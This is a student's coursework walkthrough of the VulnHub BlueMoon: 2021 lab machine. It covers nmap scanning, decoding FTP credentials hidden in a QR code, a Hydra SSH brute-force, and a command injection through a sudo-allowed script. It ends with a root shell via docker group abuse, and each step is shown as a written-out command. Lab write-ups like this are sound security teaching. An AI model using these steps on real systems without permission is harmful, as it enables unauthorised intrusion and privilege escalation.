# BlueMoon (VulnHub) — System Hacking Walkthrough

Full compromise of the VulnHub **BlueMoon: 2021** machine, from initial recon to root, by chaining a hidden QR code, leaked FTP credentials, a brute-forced SSH login and `docker` group privilege escalation.

| | |
|---|---|
| **Author** | Sara Ayra Binti Sh Ahmad Zakie |
| **Module** | IKB21403 Vulnerability Analysis, Week 3 practical |
| **Target** | BlueMoon: 2021 (VulnHub) |

> **Disclaimer:** All testing was done against an intentionally vulnerable machine in an isolated lab, for coursework. Do not test systems you don't own or have permission to test.

## Contents

- [Lab environment](#lab-environment)
- [Objective](#objective)
- [1. Reconnaissance and port scanning](#1-reconnaissance-and-port-scanning)
- [2. Web enumeration](#2-web-enumeration)
- [3. QR code and FTP information](#3-qr-code-and-ftp-information)
- [4. FTP access](#4-ftp-access)
- [5. SSH access and user flag](#5-ssh-access-and-user-flag)
- [6. Privilege escalation: robin → jerry](#6-privilege-escalation-robin--jerry)
- [7. Docker group and root escalation](#7-docker-group-and-root-escalation)
- [Security findings and mitigations](#security-findings-and-mitigations)
- [Conclusion](#conclusion)

## Lab environment

| | |
|---|---|
| Attacker | Kali Linux |
| Target | BlueMoon: 2021 (VulnHub) |
| Target IP | `192.168.100.177` |
| Network | Local lab network, `192.168.100.0/24` |

Both machines were on the same network, so Kali could reach BlueMoon directly. All commands below were run from the Kali terminal.

## Objective

System hacking, as covered in the Week 3 material, follows reconnaissance, scanning, gaining access and privilege escalation. This exercise focused on BlueMoon and documents the main steps used to reach root.

## 1. Reconnaissance and port scanning

A local network sweep identified BlueMoon among the live hosts, followed by a service/version scan:

```bash
nmap -sC -sV 192.168.100.177
```

| Port | Service | Version |
|---|---|---|
| 21/tcp | FTP | vsftpd 3.0.3 |
| 22/tcp | SSH | OpenSSH 7.9p1 |
| 80/tcp | HTTP | Apache httpd 2.4.38, title "BlueMoon:2021" |

Three open ports gave three directions to investigate: FTP for files, SSH for remote login, and HTTP for web enumeration.

![Host discovery and Nmap scan identifying FTP, SSH and HTTP](screenshots/01-recon-nmap.png)

## 2. Web enumeration

The web server on port 80 displayed a BlueMoon-themed welcome page.

![BlueMoon web page reachable on port 80](screenshots/02-web-port80.png)

While enumerating the web server, the path `/hidden_text` was found to return a maintenance-style page instead of a 404:

```bash
curl -s http://192.168.100.177/hidden_text
```

![/hidden_text returning a maintenance message](screenshots/03-hidden-text-page.png)

Viewing the page source revealed a link to a hidden QR code image, `.QR_C0d3.png`, referenced in an anchor tag at the bottom of the page.

![Page source showing the hidden QR image link](screenshots/04-page-source-qr-link.png)

## 3. QR code and FTP information

`zbar-tools` was installed to decode the hidden QR image after downloading it directly from the web server:

```bash
sudo apt update
sudo apt install zbar-tools
curl -s http://192.168.100.177/hidden_text | grep -i qr
wget http://192.168.100.177/.QR_C0d3.png
zbarimg .QR_C0d3.png
```

The decoded QR content was a small shell script embedding FTP connection details: the username `userftp` and a password.

![zbarimg decoding the hidden QR code to reveal FTP credentials](screenshots/05-qr-decode-ftp-creds.png)

## 4. FTP access

Logging into FTP with the decoded credentials exposed two files, `information.txt` and `p_lists.txt`:

```bash
ftp 192.168.100.177
Name: userftp
Password: ********
ftp> ls
ftp> get information.txt
ftp> get p_lists.txt
ftp> bye
```

`information.txt` indicated that the account `robin` had a weak password and pointed to the password list for cracking.

![FTP login and download of information.txt and p_lists.txt](screenshots/06-ftp-login-download.png)

## 5. SSH access and user flag

The password list from FTP was used with Hydra to brute-force the SSH login for `robin`:

```bash
hydra -l robin -P p_lists.txt -t 4 ssh://192.168.100.177
```

Hydra returned a valid credential pair for the `robin` account. Logging in over SSH and checking the home directory confirmed the first flag:

```bash
ssh robin@192.168.100.177
$ ls
$ cat user1.txt
```

![SSH login as robin and the user-1 flag](screenshots/07-ssh-login-user-flag.png)

**User flag:** `Fl4g{u5er1r34ch3d5ucc355fully}`

## 6. Privilege escalation: robin → jerry

`sudo -l` showed that `robin` could run `/home/robin/project/feedback.sh` as `jerry` without a password:

```text
User robin may run the following commands on bluemoon:
    (jerry) NOPASSWD: /home/robin/project/feedback.sh
```

The script prompts for a name and a line of feedback, then executes the feedback input directly without sanitising it. Supplying `/bin/bash` as the feedback input spawned a shell running as `jerry`.

![sudo -l output and the contents of feedback.sh](screenshots/08-sudo-l-feedback-script.png)

Running the script and entering `/bin/bash` at the feedback prompt dropped into a shell as `jerry`, confirmed with `whoami` and `id`. The `id` output also showed `jerry` is a member of the `docker` group.

![Breaking out of feedback.sh into a jerry shell; jerry is in the docker group](screenshots/09-jerry-shell-docker-group.png)

## 7. Docker group and root escalation

Because `jerry` belongs to the `docker` group, Docker could mount the host filesystem inside a container and obtain root on the underlying host:

```bash
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
```

Inside the container shell, `whoami` returned `root` and `id` confirmed UID 0. `/root` contained the final flag.

```bash
# whoami
root
# id
uid=0(root) gid=0(root) ...
# cd /root
# ls -la
# cat root.txt
```

![Root shell obtained via Docker group abuse, with root.txt captured](screenshots/10-root-flag-docker.png)

**Root flag:** `Fl4g{r00t-H4ckTh3P14n3t0nc34g41n}`

## Security findings and mitigations

1. **Exposed FTP service and sensitive files**
   - Disable FTP if it is not required.
   - Use SFTP/SSH or FTPS when file transfer is required.
   - Do not store credentials or password lists in publicly reachable locations.
2. **Weak/reusable passwords**
   - Use long, unique passwords.
   - Add rate limiting and account lockout controls where appropriate.
   - Use MFA for important remote-access services.
3. **Sensitive information hidden in a web page**
   - Do not place credentials or secrets in HTML comments, hidden paths or downloadable files.
   - Apply proper authentication and authorization to sensitive resources.
4. **Unsafe sudo permission**
   - Do not allow a normal user to run an interactive or user-controlled script as another account without a password.
   - Restrict sudo rules to the minimum required command and validate all input.
5. **Docker group privilege**
   - Treat membership of the `docker` group as highly privileged, effectively root-equivalent.
   - Do not give untrusted users access to the Docker socket.
   - Consider rootless containers and stronger container isolation where suitable.

## Conclusion

The BlueMoon lab demonstrated a system-hacking chain from initial access to root: the open web service led to a hidden resource, the hidden resource led to a QR code with FTP information, the FTP files led to SSH access, and local permissions eventually led to root. Small recoverable mistakes — re-fetching the password list before Hydra could use it, installing `zbar-tools` before decoding the QR code — were part of the normal process. The exercise was completed in the intended controlled lab environment.

## References

- IKB21403 Vulnerability Analysis – Week 3 lecture/task material.
- [VulnHub – BlueMoon: 2021](https://www.vulnhub.com/entry/bluemoon-2021,750/)
- Tools used: Nmap, curl, zbarimg, FTP client, Hydra, SSH, Docker.
